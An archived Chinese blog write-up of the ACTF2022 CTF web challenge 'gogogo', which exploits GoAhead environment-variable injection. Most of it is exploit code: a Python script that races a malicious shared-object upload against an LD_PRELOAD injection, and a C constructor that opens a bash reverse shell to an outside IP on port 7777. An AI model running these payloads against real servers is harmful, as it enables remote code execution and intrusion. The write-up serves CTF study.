---
title: 【ACTF2022】gogogo
author: blog
blog_name: 正汰的学习笔记 - 即使某天正汰消失了，正太依旧是我的唯一
blog_url: https://blog.hz2016.com/
source_url: https://blog.hz2016.com/2022/07/%E3%80%90actf2022%E3%80%91gogogo
published_at: '2022-07-08'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- Web
- 环境变量注入
summary: 看了下居然一个月没有更新博客了，赶快把最近的比赛搬出来水一水 ACTF居然在我期末周考试，然后我还要预习那些考…
license: 版权归原作者所有
content_hash: sha256:0ad057eb3f580a815a1c361fa1c109e9eb3676111c6cb82878862bbcd97cf225
---

> **原文标题**：【ACTF2022】gogogo
> **作者 / 博客**：blog（[正汰的学习笔记 - 即使某天正汰消失了，正太依旧是我的唯一](https://blog.hz2016.com/)）
> **原文链接**：<https://blog.hz2016.com/2022/07/%E3%80%90actf2022%E3%80%91gogogo>
> **发布日期**：2022-07-08 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

看了下居然一个月没有更新博客了，赶快把最近的比赛搬出来水一水
ACTF居然在我期末周考试，然后我还要预习那些考试科目，所以阿，只做了一题，V&N的烨师傅尝试做第二题，思路有了但是没有时间做。

这一题呢主要是通过GoAhead环境变量注入
在做题之前呢，搜了下，找到了一篇相关的[Vulhub漏洞复现](https://www.leavesongs.com/PENETRATION/goahead-en-injection-cve-2021-42342.html)的文章
具体的就这些
[Github-exploits](https://github.com/team-s2/ACTF-2022/tree/main/web/gogogo/exploits)
exp.py

```python
import requests, random
from concurrent import futures
from requests_toolbelt import MultipartEncoder
hack_so = open('hack.so','rb').read()
def upload(url):
    m = MultipartEncoder(
        fields = {
            'file':('1.txt', hack_so,'application/octet-stream')
        }
    )
    r = requests.post(
        url = url,
        data=m,
        headers={'Content-Type': m.content_type}
    )
def include(url):
    m = MultipartEncoder(
        fields = {
            'LD_PRELOAD': '/proc/self/fd/7',
        }
    )
    r = requests.post(
        url = url,
        data=m,
        headers={'Content-Type': m.content_type}
    )
def race(method):
    url = 'http://localhost:10218/cgi-bin/hello'
    if method == 'include':
        include(url)
    else:
        upload(url)
def main():
    task = ['upload','include'] * 1000
    random.shuffle(task) #
    with futures.ThreadPoolExecutor(max_workers=5) as executor:
        results = list(executor.map(race, task))
if __name__ == "__main__":
    main()
```

hack.c

```c
#include
#include
#include
__attribute__ ((__constructor__)) void aaanb(void)
{
    unsetenv("LD_PRELOAD");
    system("touch /tmp/success");
    system("/bin/bash -c 'bash -i >& /dev/tcp/150.158.58.29/7777 0>&1'");
}
```

hack.so
github上自行提取
